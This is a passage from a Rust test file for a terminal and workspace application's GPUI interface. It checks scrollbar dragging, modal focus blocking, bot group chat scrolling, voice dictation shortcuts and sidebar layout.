            assert!(s.live.get_mut(&pane).unwrap().pane.scroll(20));
            cx.notify();
        });
    });
    cx.run_until_parked();

    let track = cx.debug_bounds("scrollbar").expect("scrollbar track");
    let thumb = cx.debug_bounds("scrollbar-thumb").expect("scrollbar thumb");
    // Grab thumb and drag all the way to the top while moving pointer horizontally out of the track.
    cx.simulate_mouse_down(thumb.center(), MouseButton::Left, Modifiers::default());
    cx.simulate_mouse_move(
        point(track.origin.x - px(80.), track.origin.y),
        Some(MouseButton::Left),
        Modifiers::default(),
    );
    cx.run_until_parked();
    let top_offset = cx.update(|_, cx| view.read(cx).live[&pane].pane.scroll_offset());
    assert_eq!(
        top_offset, 100,
        "dragging to top must reach full scrollback"
    );

    // Continue dragging all the way to the bottom and release.
    cx.simulate_mouse_move(
        point(track.origin.x - px(80.), track.bottom() + px(20.)),
        Some(MouseButton::Left),
        Modifiers::default(),
    );
    cx.run_until_parked();
    assert_eq!(
        cx.update(|_, cx| view.read(cx).live[&pane].pane.scroll_offset()),
        0
    );
    // Scrollbar remains visible while dragging through bottom so user can pull back up.
    assert!(cx.debug_bounds("scrollbar").is_some());
    cx.simulate_mouse_up(
        point(track.origin.x - px(80.), track.bottom()),
        MouseButton::Left,
        Modifiers::default(),
    );
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("scrollbar").is_none(),
        "releasing drag at bottom hides scrollbar"
    );

    // Re-scroll, then enter alt-screen -> scrollbar hides immediately.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            use krill_proto::screen::Msg as _;
            use krill_proto::term_modes::Modes;
            s.live.get_mut(&pane).unwrap().pane.scroll(30);
            let modes = Modes {
                kitty: 0,
                flags: Modes::ALT_SCREEN,
            };
            let frame = modes.encode().unwrap();
            let (kind, body) = ipc::read_frame(&mut &frame[..]).unwrap().unwrap();
            s.on_frame(pane, kind, &body, cx);
        });
    });
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("scrollbar").is_none(),
        "alt-screen must hide scrollbar"
    );

    // Leave alt-screen, shrink below 5 cols -> scrollbar stays hidden.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            use krill_proto::screen::Msg as _;
            use krill_proto::term_modes::Modes;
            let modes = Modes::default();
            let frame = modes.encode().unwrap();
            let (kind, body) = ipc::read_frame(&mut &frame[..]).unwrap().unwrap();
            s.on_frame(pane, kind, &body, cx);
            s.live
                .get_mut(&pane)
                .unwrap()
                .pane
                .show_cold(
                    krill_proto::SessionId(9),
                    Cold {
                        screen: vec![Op::Reset { cols: 4, lines: 10 }],
                        history: vec![row("a"), row("b"), row("c")],
                    },
                )
                .unwrap();
            s.live.get_mut(&pane).unwrap().pane.scroll(2);
            cx.notify();
        });
    });
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("scrollbar").is_none(),
        "narrow panes (< 5 cols) must hide scrollbar"
    );
}

#[gpui::test]
fn round2_shell_bot_dialogs_and_group_composer_shortcuts(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("round2-shell-bot-checks"));
    cx.simulate_resize(gpui::size(px(1400.), px(900.)));

    // R2A-13: opening NewBot after closing settings (which sets files.refocus = true) must
    // block sync_files from stealing focus back to the workspace.
    cx.update(|_, cx| {
        view.update(cx, |s, cx| {
            s.bot_rpc_override = Some(Arc::new(|_| Ok(krill_proto::bots::BotRpcResponse::Ok)));
            s.files.refocus = true;
            s.request_new_bot(None, None, cx);
        });
    });
    cx.run_until_parked();
    cx.update(|window, cx| {
        let s = view.read(cx);
        assert!(s.bot_ui.new_bot.is_some());
        assert!(
            s.has_workspace_focus_blocker(),
            "NewBot dialog must be counted as a workspace focus blocker (R2A-13)"
        );
        assert!(
            !s.focus.is_focused(window),
            "sync_files must not steal focus back to Shell workspace while NewBot is open"
        );
    });
    view.update(cx, |s, cx| {
        s.bot_ui.new_bot = None;
        cx.notify();
    });
    cx.run_until_parked();

    // R2A-10: Shift+Enter in Bot Group Chat composer inserts a newline without sending.
    let key = super::bot_group_chat::GroupRoomKey {
        host: krill_app_core::hosts::HostId::Local,
        group_id: "grp-alpha".to_owned(),
        thread_id: Some("thr-2".to_owned()),
    };
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.open_bot_group_on(
                &krill_app_core::hosts::HostId::Local,
                "grp-alpha",
                Some("thr-2"),
                Some(window),
                cx,
            );
        });
    });
    cx.run_until_parked();
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            let composer = s.ensure_group_composer(&key, window, cx);
            composer.update(cx, |inp, cx| {
                inp.set_value("hello".to_owned(), window, cx);
                inp.focus(window, cx);
            });
        });
    });
    cx.run_until_parked();
    cx.simulate_keystrokes("shift-enter");
    cx.run_until_parked();
    view.read_with(cx, |s, cx| {
        let room = s.bot_ui.group_chat.rooms.get(&key).unwrap();
        let val = room.composer.as_ref().unwrap().0.read(cx).value();
        assert!(
            val.contains('\n'),
            "Shift+Enter in group composer must insert a newline, got {val:?}"
        );
        assert!(
            !room.sending,
            "Shift+Enter in group composer must not send the message (R2A-10)"
        );
    });
}

#[gpui::test]
fn quick_open_root_uses_workspace_folder_when_no_pane_focused(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("quick-open-empty-ws"));
    let ws_dir = PathBuf::from("/remote/project-root");
    view.update(cx, |s, cx| {
        s.layout.deactivate();
        s.sidebar.update(cx, |sb, cx| {
            sb.set_remote_snapshot_for_test(
                "studio",
                krill_app_core::hosts::HostStatus::Connected,
                sidebar::Snapshot {
                    sessions: Vec::new(),
                    trees: BTreeMap::from([(ws_dir.clone(), vec![ws_dir.clone()])]),
                },
                cx,
            );
            sb.select_worktree(Some(ws_dir.clone()), cx);
        });
    });
    cx.run_until_parked();
    view.read_with(cx, |s, cx| {
        assert!(s.layout.focused().is_none());
        assert_eq!(s.quick_open_root(cx), ws_dir);
    });
}

#[gpui::test]
fn command_palette_open_settings_keeps_modal_focus(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("palette-modal-focus"));
    cx.update(|window, cx| {
        view.update(cx, |s, cx| s.toggle_command_palette(window, cx));
    });
    cx.run_until_parked();
    cx.update(|window, cx| {
        let palette = view.read(cx).jump.as_ref().unwrap().0.clone();
        view.update(cx, |s, cx| {
            s.on_palette_event(
                &palette,
                &jump::Event::Action(jump::ActionKind::OpenSettings),
                window,
                cx,
            );
        });
    });
    cx.run_until_parked();
    cx.update(|window, cx| {
        let shell = view.read(cx);
        assert!(shell.settings().is_some(), "settings modal must open");
        assert!(
            !shell.focus.is_focused(window),
            "palette must not steal focus back to terminal after opening Settings modal"
        );
    });
}

#[gpui::test]
fn tab_menu_toggle_chat_activates_and_toggles_inactive_tab(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("tab-menu-toggle-chat"));
    let (pane_a, pane_b) = view.update(cx, |s, cx| {
        let pane_a = s.layout.active_tab().focused;
        s.layout.set_session(pane_a, SessionId(11));
        s.layout.new_tab();
        let pane_b = s.layout.active_tab().focused;
        s.layout.set_session(pane_b, SessionId(22));
        s.layout.activate(0);
        s.tab_context_menu = Some((pane_b, gpui::point(px(40.), px(40.))));
        cx.notify();
        (pane_a, pane_b)
    });
    cx.run_until_parked();
    let item = cx
        .debug_bounds("tab-menu-toggle-chat")
        .expect("tab-menu-toggle-chat must render for inactive session tab");
    cx.simulate_click(item.center(), gpui::Modifiers::default());
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert_eq!(
            s.layout.focused(),
            Some(pane_b),
            "clicking Toggle Chat View on inactive Tab B must activate Tab B"
        );
        assert!(
            s.layout.chat_view(pane_a).is_none(),
            "Tab A chat_view must remain untouched"
        );
        assert!(
            s.layout.chat_view(pane_b).is_some(),
            "Tab B chat_view must be toggled"
        );
    });
}

#[gpui::test]
fn plain_text_paste_survives_drop_policy_change(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("plain-text-paste-policy"));
    let pane = layout_of(&view, cx).active_tab().focused;
    let paste_id = cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.layout.set_session(pane, SessionId(1));
            s.sync(cx);
            // Simulate foreground drop_policy changing between clipboard read start and completion.
            s.begin_plain_paste_with_policy_for_test(
                krill_term::paste::DropPolicy {
                    shell: krill_term::paste::ShellFamily::Posix,
                    image_attachments: true,
                    windows_images: false,
                },
                window,
                cx,
            )
            .expect("queued paste")
        })
    });
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.complete_attachment_paste_for_test(
                paste_id,
                Some(b"hello world".to_vec()),
                false,
                window,
                cx,
            );
        });
    });
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(
            s.live
                .get(&pane)
                .is_some_and(|l| l.pane.has_pending_input()),
            "plain text clipboard paste must not be dropped when drop_policy changes"
        );
    });
}

#[gpui::test]
fn cli_file_open_uses_local_host_when_remote_tab_focused(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("cli-file-open-local"));
    let remote = krill_app_core::hosts::HostId::Remote("studio".into());
    view.update(cx, |s, cx| {
        let pane = s.layout.active_tab().focused;
        s.layout.set_host(pane, remote.clone());
        cx.notify();
    });
    cx.run_until_parked();
    let local_file = PathBuf::from("/tmp/local-from-cli.rs");
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            s.apply_file_requests(
                vec![super::files::CliFileRequest {
                    id: 1,
                    kind: super::files::CliFileActionKind::Open,
                    path: local_file.clone(),
                    worktree: PathBuf::new(),
                    relative_path: String::new(),
                    line: None,
                    column: None,
                    focus: false,
                }],
                window,
                cx,
            );
        });
    });
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        let focused = s.layout.focused().expect("opened file pane");
        assert_eq!(s.layout.file(focused), Some(local_file.as_path()));
        assert!(
            s.layout.host(focused).is_local(),
            "local CLI file open must open on HostId::Local even when a remote tab was focused"
        );
    });
}

#[gpui::test]
fn tab_close_and_session_switch_modals_block_background_shortcuts_and_close_on_cmd_w(
    cx: &mut TestAppContext,
) {
    let (view, cx) = open(cx, state_path("modal-overlay-blocking"));
    let pane = layout_of(&view, cx).tabs()[0].focused;
    view.update(cx, |s, cx| {
        s.confirm_close_tab = Some(pane);
        cx.notify();
    });
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(s.has_dialog_or_viewer_overlay());
        assert!(s.has_workspace_focus_blocker());
    });
    // Cmd+D while confirm_close_tab is open must not split the underlying pane.
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).visible().len(), 1);
    // Cmd+W closes the blocking dialog rather than the underlying pane.
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(s.confirm_close_tab.is_none());
        assert_eq!(s.layout.tabs().len(), 1);
    });

    // Repeat for pending_running_close.
    view.update(cx, |s, cx| {
        s.pending_running_close = Some((PendingRunningClose::Tab(pane), false));
        cx.notify();
    });
    cx.run_until_parked();
    view.read_with(cx, |s, _| assert!(s.has_dialog_or_viewer_overlay()));
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(s.pending_running_close.is_none());
        assert_eq!(s.layout.tabs().len(), 1);
    });
}

#[gpui::test]
fn close_daemon_session_clears_workspace_closing_on_error(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("close-daemon-clears-closing"));
    // Disconnected target keeps workspace_closing so stale snapshots cannot resurrect
    // the closed tab until explicitly reopened, while surfacing an error notice.
    let remote = krill_app_core::hosts::HostId::Remote("offline".into());
    view.update(cx, |s, cx| {
        s.close_daemon_session(&remote, SessionId(42), cx);
    });
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(
            s.workspace_closing
                .contains(&(remote.clone(), SessionId(42))),
            "missing host target must retain workspace_closing against stale snapshots"
        );
        assert!(s.notice.is_some());
    });

    // Failing daemon call must clear workspace_closing so the live session is not hidden.
    view.update(cx, |s, cx| {
        s.close_call = Some(Arc::new(|_| {
            Err(std::io::Error::new(
                std::io::ErrorKind::TimedOut,
                "simulated timeout",
            ))
        }));
        s.close_daemon_session(&krill_app_core::hosts::HostId::Local, SessionId(43), cx);
    });
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(
            !s.workspace_closing
                .contains(&(krill_app_core::hosts::HostId::Local, SessionId(43))),
            "failed daemon close must remove session from workspace_closing"
        );
    });
}

#[gpui::test]
fn bot_home_tab_is_protected_across_close_bulk_close_and_rename(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("ui03-bot-home-protect"));
    let home_sid = SessionId(701);
    let side_sid = SessionId(702);
    let (home_pane, side_pane) = view.update(cx, |s, cx| {
        let p0 = s.layout.active_tab().focused;
        s.layout.set_session(p0, home_sid);
        s.layout.new_tab();
        let p1 = s.layout.active_tab().focused;
        s.layout.set_session(p1, side_sid);
        s.sidebar_bots = vec![section_bot(
            "bot-alpha",
            "Alpha",
            vec![
                live_chat("bot-alpha", 701, None),
                live_chat("bot-alpha", 702, Some("side-thread")),
            ],
        )];
        s.layout.activate(0);
        cx.notify();
        (p0, p1)
    });
    cx.run_until_parked();

    // 1. Direct request_close_tab, maybe_close_pane, CloseTab, ClosePane, and begin_tab_rename on Home tab are all no-ops.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            assert!(s.is_bot_home_tab(0));
            assert!(s.is_tab_unclosable(0));
            s.request_close_tab(0, cx);
            s.maybe_close_pane(home_pane, cx);
            s.begin_tab_rename(0, window, cx);
            assert!(s.tab_rename.is_none());
        });
    });
    cx.simulate_keystrokes("cmd-w");
    cx.simulate_keystrokes("cmd-shift-w");
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert_eq!(s.layout.tabs().len(), 2);
        assert!(s.layout.tab_of_pane(home_pane).is_some());
        assert!(!s.closed_sessions.contains(&home_sid));
    });

    // 2. Bulk close ("Close Other Tabs" / "Close Tabs to Left") from side tab preserves Home tab.
    view.update(cx, |s, cx| {
        let side_idx = s.layout.tab_of_pane(side_pane).unwrap();
        s.close_other_tabs(side_idx, cx);
        s.close_tabs_to_left(side_idx, cx);
    });
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(s.layout.tab_of_pane(home_pane).is_some());
        assert!(!s.closed_sessions.contains(&home_sid));
    });
}

#[gpui::test]
fn bot_group_chat_timeline_auto_scrolls_on_load_and_send_and_preserves_scroll_up(
    cx: &mut TestAppContext,
) {
    use krill_proto::bots::{
        BotGroupChat, BotGroupMessage, BotGroupReplyAudience, BotGroupRoomView, BotGroupSummary,
        BotId, BotRpcRequest, BotRpcResponse,
    };
    let (view, cx) = open(cx, state_path("ui04-group-scroll"));
    let host = krill_app_core::hosts::HostId::Local;
    let group_id = "grp-scroll".to_owned();
    let bot_id = BotId::new("b1").unwrap();
    let msgs: Vec<BotGroupMessage> = (0..30)
        .map(|i| BotGroupMessage {
            message_id: format!("m-{i}"),
            group_id: group_id.clone(),
            thread_id: "t-1".into(),
            sender_id: "owner".into(),
            sender_name: "Owner".into(),
            body: format!("Message line {i}\n{}\n", "details ".repeat(12)),
            mentions: Vec::new(),
            created_at_ms: 1_700_000_000_000 + u64::try_from(i).unwrap() * 1000,
            in_progress: false,
        })
        .collect();
    let room_msgs = std::sync::Arc::new(std::sync::Mutex::new(msgs));
    let room_msgs_rpc = room_msgs.clone();
    let gid_rpc = group_id.clone();
    let bid_rpc = bot_id.clone();

    let key = super::bot_group_chat::GroupRoomKey {
        host: host.clone(),
        group_id: group_id.clone(),
        thread_id: Some("t-1".into()),
    };
    let rpc: krill_bots_ui::bots::rpc::BotRpcCall = std::sync::Arc::new(move |req| match req {
        BotRpcRequest::ReadGroupRoom { .. } => Ok(BotRpcResponse::GroupRoom(BotGroupRoomView {
            group: BotGroupChat {
                id: gid_rpc.clone(),
                name: "Test Group".into(),
                bot_ids: vec![bid_rpc.clone()],
                description: String::new(),
                created_at_ms: 1,
                updated_at_ms: 1,
            },
            reply_audience: BotGroupReplyAudience::All,
            threads: Vec::new(),
            active_thread_id: Some("t-1".into()),
            messages: room_msgs_rpc.lock().unwrap().clone(),
            has_earlier: true,
            active_turns: Vec::new(),
        })),
        BotRpcRequest::SendGroupMessage { text, .. }
        | BotRpcRequest::SendGroupMessageWithAudience { text, .. } => {
            let posted = BotGroupMessage {
                message_id: "m-new".into(),
                group_id: gid_rpc.clone(),
                thread_id: "t-1".into(),
                sender_id: "owner".into(),
                sender_name: "Owner".into(),
                body: text.clone(),
                mentions: Vec::new(),
                created_at_ms: 1_700_000_999_000,
                in_progress: false,
            };
            room_msgs_rpc.lock().unwrap().push(posted.clone());
            Ok(BotRpcResponse::GroupMessagePosted {
                message: posted,
                dispatched_bots: Vec::new(),
            })
        }
        _ => Ok(BotRpcResponse::Ok),
    });

    cx.simulate_resize(gpui::size(px(900.), px(420.)));
    view.update(cx, |s, cx| {
        s.sidebar_collapsed = true;
        s.panel_collapsed = true;
        s.bot_rpc_override = Some(rpc);
        s.sidebar_bots = vec![section_bot("b1", "Bot1", Vec::new())];
        s.sidebar_groups = vec![super::bot_section::SidebarGroup {
            host: host.clone(),
            summary: BotGroupSummary {
                group: BotGroupChat {
                    id: group_id.clone(),
                    name: "Test Group".into(),
                    bot_ids: vec![bot_id.clone()],
                    description: String::new(),
                    created_at_ms: 1,
                    updated_at_ms: 1,
                },
                reply_audience: BotGroupReplyAudience::All,
                threads: Vec::new(),
                latest_message: None,
                active_turns: Vec::new(),
            },
        }];
        let pane = s.layout.active_tab().focused;
        s.layout.set_group_pane(
            pane,
            Some(krill_app_core::layout::GroupPaneTarget {
                group_id: group_id.clone(),
                thread_id: Some("t-1".into()),
            }),
        );
        s.bot_ui.group_chat.rooms.entry(key.clone()).or_default();
        s.poll_group_room(key.clone(), cx);
    });
    cx.run_until_parked();

    // 1. Initial load scrolls down to the bottom of the overflowing virtualized timeline.
    view.read_with(cx, |s, _| {
        let state = s.bot_ui.group_chat.rooms.get(&key).unwrap();
        let list = state
            .timeline
            .list_state
            .as_ref()
            .expect("virtualized group timeline ListState must initialize");
        assert!(
            list.item_count() >= 10,
            "timeline must hold loaded messages; count={}",
            list.item_count()
        );
        assert!(
            list.is_following_tail(),
            "initial load must follow tail at bottom"
        );
        assert!(
            list.logical_scroll_top().item_ix > 0,
            "timeline must overflow viewport; logical_scroll_top={:?}",
            list.logical_scroll_top()
        );
    });

    // 2. When user scrolls up away from bottom, a polled reply preserves scroll position.
    view.update(cx, |s, cx| {
        let state = s.bot_ui.group_chat.rooms.get_mut(&key).unwrap();
        let list = state.timeline.list_state.as_ref().unwrap();
        list.scroll_to(gpui::ListOffset {
            item_ix: 0,
            offset_in_item: px(0.),
        });
        state.follow_paused = true;
        room_msgs.lock().unwrap().push(BotGroupMessage {
            message_id: "m-reply".into(),
            group_id: group_id.clone(),
            thread_id: "t-1".into(),
            sender_id: "b1".into(),
            sender_name: "Bot1".into(),
            body: "New reply while scrolled up".into(),
            mentions: Vec::new(),
            created_at_ms: 1_700_000_500_000,
            in_progress: false,
        });
        s.poll_group_room(key.clone(), cx);
    });
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        let state = s.bot_ui.group_chat.rooms.get(&key).unwrap();
        let list = state.timeline.list_state.as_ref().unwrap();
        assert!(
            !list.is_following_tail(),
            "polled reply while scrolled up must keep follow_tail paused"
        );
        assert_eq!(
            list.logical_scroll_top().item_ix,
            0,
            "polled reply must preserve scrolled-up reading position: {:?}",
            list.logical_scroll_top()
        );
    });

    // 3. Sending a new message re-enables follow and scrolls back to the bottom.
    cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            let input = s.ensure_group_composer(&key, window, cx);
            input.update(cx, |st, cx| st.set_value("hello team", window, cx));
            if let Some(r) = s.bot_ui.group_chat.rooms.get_mut(&key) {
                r.draft = "hello team".into();
            }
            s.send_group_composer_message(key.clone(), window, cx);
        });
    });
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        let state = s.bot_ui.group_chat.rooms.get(&key).unwrap();
        let list = state.timeline.list_state.as_ref().unwrap();
        assert!(
            list.is_following_tail(),
            "sending a message must re-enable follow_tail"
        );
        assert!(
            list.logical_scroll_top().item_ix > 0,
            "sending a message must scroll timeline back to bottom; logical_scroll_top={:?}",
            list.logical_scroll_top()
        );
    });
}

#[gpui::test]
fn voice_shortcut_sync_retries_after_initial_error_and_updates_shortcut(cx: &mut TestAppContext) {
    use krill_proto::voice::{
        VoiceConfig, VoiceConnectionStatus, VoiceReply, VoiceRequest, VoiceStatusInfo,
    };
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
    let (view, cx) = open(cx, state_path("ui06-voice-sync-retry"));
    let should_fail = Arc::new(AtomicBool::new(true));
    let fail_c = Arc::clone(&should_fail);
    let config_calls = Arc::new(AtomicUsize::new(0));
    let config_calls_c = Arc::clone(&config_calls);
    let voice_call: krill_app_core::voice::VoiceCall = Arc::new(move |req| match req {
        VoiceRequest::Status => {
            if fail_c.load(Ordering::SeqCst) {
                Err(std::io::Error::new(
                    std::io::ErrorKind::ConnectionRefused,
                    "daemon starting",
                ))
            } else {
                Ok(VoiceReply::Status(VoiceStatusInfo {
                    available: true,
                    status: VoiceConnectionStatus::Ready,
                    app_version: Some("1.5.0".into()),
                    engine_ready: true,
                    engine_error: None,
                    refine_available: true,
                    refine_enabled: true,
                    vocab_count: 0,
                }))
            }
        }
        VoiceRequest::ConfigGet => {
            config_calls_c.fetch_add(1, Ordering::SeqCst);
            if fail_c.load(Ordering::SeqCst) {
                Err(std::io::Error::new(
                    std::io::ErrorKind::ConnectionRefused,
                    "daemon starting",
                ))
            } else {
                Ok(VoiceReply::Config(VoiceConfig {
                    desktop_shortcut: "cmd-shift-v".into(),
                    ..VoiceConfig::default()
                }))
            }
        }
        _ => Err(std::io::Error::other("unused")),
    });

    // 1. First sync fails transiently -> must not stay permanently locked as loaded or ready.
    view.update(cx, |s, cx| {
        s.voice.call = Some(voice_call);
        s.ensure_voice_status_synced(cx);
    });
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(
            !s.voice.shortcut_loaded,
            "failed fetch must leave shortcut_loaded=false"
        );
        assert!(!s.voice.status_loading);
        assert!(!s.voice.pipito_ready);
    });

    // 2. Retry succeeds -> loads custom shortcut, marks shortcut_loaded=true and pipito_ready=true.
    should_fail.store(false, Ordering::SeqCst);
    view.update(cx, |s, cx| {
        s.refresh_voice_status_now(cx);
    });
    cx.run_until_parked();
    view.read_with(cx, |s, _| {
        assert!(s.voice.shortcut_loaded);
        assert_eq!(s.voice.shortcut, "cmd-shift-v");
        assert!(s.voice.pipito_ready);
    });
    assert_eq!(config_calls.load(Ordering::SeqCst), 2);
}

#[gpui::test]
fn onboarding_wizard_traps_focus_blocks_shell_shortcuts_and_closes_on_escape_from_shell(
    cx: &mut TestAppContext,
) {
    let (view, cx) = open(cx, state_path("ui11-onboarding-guard"));
    let (root, env) = first_run_env("ui11-onboarding-guard");
    cx.update(|_, cx| krill_app_core::onboarding::open_checks(&env, cx));
    cx.run_until_parked();
    assert!(cx.debug_bounds("onboarding-wizard").is_some());
    view.read_with(cx, |s, _| {
        assert!(s.has_dialog_or_viewer_overlay());
        assert!(s.has_blocking_overlay());
    });

    // Cmd+D must be blocked while onboarding modal is open.
    cx.simulate_keystrokes("cmd-d");
    cx.run_until_parked();
    assert_eq!(layout_of(&view, cx).visible().len(), 1);

    // Tab stays trapped inside onboarding-wizard focus scope.
    for _ in 0..8 {
        cx.simulate_keystrokes("tab");
        cx.run_until_parked();
        cx.update(|window, cx| {
            let wiz_focus = view
                .read(cx)
                .onboarding
                .as_ref()
                .unwrap()
                .view
                .read(cx)
                .focus_handle();
            assert!(
                wiz_focus.contains_focused(window, cx),
                "Tab must stay trapped inside onboarding-wizard"
            );
        });
    }

    // Even if focus moves back to Shell root, Cmd+W closes the onboarding modal via close_topmost_blocking_overlay.
    cx.update(|window, cx| {
        let shell_focus = view.read(cx).focus.clone();
        window.focus(&shell_focus, cx);
    });
    cx.run_until_parked();
    cx.simulate_keystrokes("cmd-w");
    cx.run_until_parked();
    assert!(cx.debug_bounds("onboarding-wizard").is_none());
    view.read_with(cx, |s, _| {
        assert!(s.onboarding.is_none());
        assert_eq!(s.layout.tabs().len(), 1);
    });
    std::fs::remove_dir_all(&root).ok();
}

#[gpui::test]
fn narrowed_sidebar_column_clips_titlebar_overflow(cx: &mut TestAppContext) {
    let (view, cx) = open(cx, state_path("ui20-sidebar-clip"));
    cx.simulate_resize(gpui::size(px(900.), px(600.)));
    view.update(cx, |s, cx| {
        s.sidebar_collapsed = false;
        s.layout.sidebar_width = 140.0;
        cx.notify();
    });
    cx.run_until_parked();
    let sidebar_col = cx.debug_bounds("sidebar-column").unwrap();
    assert!(
        f32::from(sidebar_col.size.width) <= 141.0,
        "sidebar-column must respect narrowed width 140px; got {:?}",
        sidebar_col.size.width
    );
    let titlebar = cx.debug_bounds("sidebar-titlebar").unwrap();
    assert!(
        f32::from(titlebar.right()) <= f32::from(sidebar_col.right()) + 1.0,
        "sidebar-titlebar right {} must stay clipped inside sidebar-column right {}",
        f32::from(titlebar.right()),
        f32::from(sidebar_col.right())
    );
    // Any titlebar toggle button must not extend past sidebar-column into the center tab bar.
    if let Some(toggle) = cx.debug_bounds("sidebar-toggle-btn") {
        assert!(
            f32::from(toggle.right()) <= f32::from(sidebar_col.right()) + 1.0,
            "sidebar-toggle-btn right {} bled past sidebar-column right {}",
            f32::from(toggle.right()),
            f32::from(sidebar_col.right())
        );
    }
}

#[gpui::test]
fn voice_floating_pill_renders_at_bottom_center_and_ignores_held_shortcut_and_cancels_on_escape(
    cx: &mut TestAppContext,
) {
    use super::voice::{VoiceComposerTarget, VoiceFinishKind, VoicePhase};
    use krill_app_core::hosts::HostId;
    use krill_app_core::platform::audio::AudioLevelHandle;
    use std::sync::atomic::{AtomicBool, Ordering};
    use std::time::Instant;

    let (view, cx) = open(cx, state_path("voice-floating-pill"));
    let target = VoiceComposerTarget::Chat((HostId::Local, SessionId(901)));
    let aborted = Arc::new(AtomicBool::new(false));
    let level = AudioLevelHandle::new();
    level.set(0.75);

    // 1. Entering Starting phase immediately renders the bottom-center floating pill.
    view.update(cx, |s, cx| {
        s.voice.shortcut = "Alt+Shift+Space".into();
        s.voice.shortcut_loaded = true;
        s.voice.step_level_smoothing(level.get());
        assert!((s.voice.smoothed_level - 0.75).abs() < 1e-5);
        s.voice.step_level_smoothing(0.0);
        assert!(
            (s.voice.smoothed_level - 0.525).abs() < 1e-5,
            "Pipito decay should be 0.7 * prev + 0.3 * raw"
        );
        s.voice.phase = VoicePhase::Starting {
            session_id: 1,
            target: target.clone(),
            started_at: Instant::now(),
            level: level.clone(),
            aborted: Arc::clone(&aborted),
        };
        cx.notify();
    });
    cx.run_until_parked();

    let pill_bounds = cx
        .debug_bounds("composer-voice-recording")
        .expect("floating recording pill should render immediately");
    assert!(
        cx.debug_bounds("composer-voice-cancel").is_some(),
        "floating pill must include cancel button"
    );
    assert!(
        cx.debug_bounds("composer-voice-stop").is_some(),
        "floating pill must include stop button"
    );
    let viewport = cx.update(|window, _| window.viewport_size());
    let pill_center_x = f32::from(pill_bounds.center().x);
    let viewport_center_x = f32::from(viewport.width) * 0.5;
    assert!(
        (pill_center_x - viewport_center_x).abs() <= 4.0,
        "floating pill must be horizontally centered (pill={pill_center_x}, viewport={viewport_center_x})"
    );
    assert!(
        f32::from(pill_bounds.bottom()) > f32::from(viewport.height) * 0.75,
        "floating pill must sit near the bottom of the window"
    );

    // 2. Held shortcut repeat (is_held=true) must be swallowed without stopping recording.
    let held_handled = cx.update(|window, cx| {
        view.update(cx, |s, cx| {
            let ev = gpui::KeyDownEvent {
                keystroke: gpui::Keystroke::parse("alt-shift-space").unwrap(),
                is_held: true,
                prefer_character_input: false,
            };
            s.handle_voice_shortcut(&ev, window, cx)
        })
    });
    assert!(held_handled, "held voice shortcut must return true");
    assert!(
        !aborted.load(Ordering::Acquire),
        "held shortcut repeat must not abort active recording"
    );
    view.read_with(cx, |s, _| {
        assert!(matches!(s.voice.phase, VoicePhase::Starting { .. }));
    });

    // 3. Pressing Escape cancels active dictation and flashes Finished(Cancel).
    cx.simulate_keystrokes("escape");
    cx.run_until_parked();
    assert!(
        aborted.load(Ordering::Acquire),
        "Escape must mark Starting recorder aborted"
    );
    view.read_with(cx, |s, _| {
        assert!(matches!(
            s.voice.phase,
            VoicePhase::Finished {
                kind: VoiceFinishKind::Cancel,
                ..
            }
        ));
    });
    assert!(
        cx.debug_bounds("composer-voice-finished").is_some(),
        "cancel flash pill should render"
    );

    // 4. Transcribing phase renders composer-voice-transcribing in floating pill.
    view.update(cx, |s, cx| {
        s.voice.flash_task = None;
        s.voice.phase = VoicePhase::Transcribing {
            session_id: 2,
            target: target.clone(),
        };
        cx.notify();
    });
    cx.run_until_parked();
    assert!(
        cx.debug_bounds("composer-voice-transcribing").is_some(),
        "floating transcribing pill should render"
    );
    assert!(cx.debug_bounds("composer-voice-recording").is_none());
}

/// SHELL-8: Voice dictation shortcut must not hijack a terminal pane that happens to have a cached
/// chat composer, must support focused bot group fallback, and must be blocked behind workspace
/// overlays (Jump, `QuickOpen`, Dashboard).
#[gpui::test]
fn voice_shortcut_respects_chat_mode_group_fallback_and_workspace_blockers(
    cx: &mut TestAppContext,
) {
    use super::bot_group_chat::{GroupRoomKey, RoomState};
    use super::voice::{VoiceComposerTarget, VoicePhase};
    use krill_app_core::hosts::HostId;
    use krill_proto::bots::{BotGroupChat, BotGroupReplyAudience, BotGroupSummary};

    let (view, cx) = open(cx, state_path("shell8-voice-target-and-overlays"));
    cx.update(|window, _| window.activate_window());
    let (ours, _theirs) = UnixStream::pair().unwrap();
